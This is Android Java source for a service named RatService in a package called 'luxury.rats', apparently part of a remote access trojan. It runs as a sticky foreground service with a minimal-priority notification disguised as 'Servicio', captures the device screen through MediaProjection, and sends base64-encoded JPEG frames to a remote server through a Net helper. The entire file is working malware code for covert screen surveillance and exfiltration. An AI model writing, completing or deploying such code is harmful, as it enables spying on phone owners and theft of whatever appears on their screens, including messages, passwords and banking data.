package luxury.rats;

import android.app.*;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.graphics.Bitmap;
import android.graphics.Point;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.util.Base64;
import android.view.WindowManager;
import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;
import org.json.JSONObject;

public class RatService extends Service {
    public static RatService self;
    static final String CH = "lux";
    private MediaProjection proj;
    private VirtualDisplay vd;
    private ImageReader reader;
    private HandlerThread ht;
    private Handler hh;
    private int w, h;

    @Override
    public void onCreate() {
        super.onCreate();
        self = this;
        NotificationChannel ch = new NotificationChannel(CH, "Luxury", NotificationManager.IMPORTANCE_MIN);
        getSystemService(NotificationManager.class).createNotificationChannel(ch);
        Notification n = new Notification.Builder(this, CH)
                .setContentTitle("Servicio").setContentText("En ejecucion")
                .setSmallIcon(android.R.drawable.stat_notify_sync).build();
        if (Build.VERSION.SDK_INT >= 29)
            startForeground(1, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        else startForeground(1, n);
        Net.start(this);
    }

    @Override
    public int onStartCommand(Intent i, int f, int s) {
        if (i != null && i.hasExtra("data")) startCap(i.getIntExtra("code", 0), i.getParcelableExtra("data"));
        return START_STICKY;
    }

    private void startCap(int code, Intent data) {
        if (proj != null) return;
        MediaProjectionManager m = (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
        proj = m.getMediaProjection(code, data);
        Point p = new Point();
        ((WindowManager) getSystemService(WINDOW_SERVICE)).getDefaultDisplay().getRealSize(p);
        w = p.x / 2; h = p.y / 2;
        ht = new HandlerThread("cap"); ht.start(); hh = new Handler(ht.getLooper());
        reader = ImageReader.newInstance(w, h, android.graphics.PixelFormat.RGBA_8888, 2);
        vd = proj.createVirtualDisplay("lux", w, h, getResources().getDisplayMetrics().densityDpi,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, reader.getSurface(), null, hh);
        if (Build.VERSION.SDK_INT >= 34)
            startForeground(1, new Notification.Builder(this, CH)
                    .setContentTitle("Servicio").setContentText("Pantalla")
                    .setSmallIcon(android.R.drawable.stat_notify_sync).build(),
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC | ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION);
    }

    public void snap() {
        if (reader == null) return;
        Image img = reader.acquireLatestImage();
        if (img == null) return;
        try {
            Image.Plane pl = img.getPlanes()[0];
            ByteBuffer buf = pl.getBuffer();
            int rs = pl.getRowStride(), ps = pl.getPixelStride();
            int rw = rs / ps;
            Bitmap b = Bitmap.createBitmap(rw, h, Bitmap.Config.ARGB_8888);
            b.copyPixelsFromBuffer(buf);
            Bitmap out = rw == w ? b : Bitmap.createBitmap(b, 0, 0, w, h);
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            out.compress(Bitmap.CompressFormat.JPEG, 55, bos);
            JSONObject o = new JSONObject();
            o.put("type", "screen");
            o.put("img", Base64.encodeToString(bos.toByteArray(), Base64.NO_WRAP));
            Net.send(o);
            if (out != b) out.recycle();
            b.recycle();
        } catch (Exception e) {
        } finally {
            img.close();
        }
    }

    @Override
    public IBinder onBind(Intent i) { return null; }
}
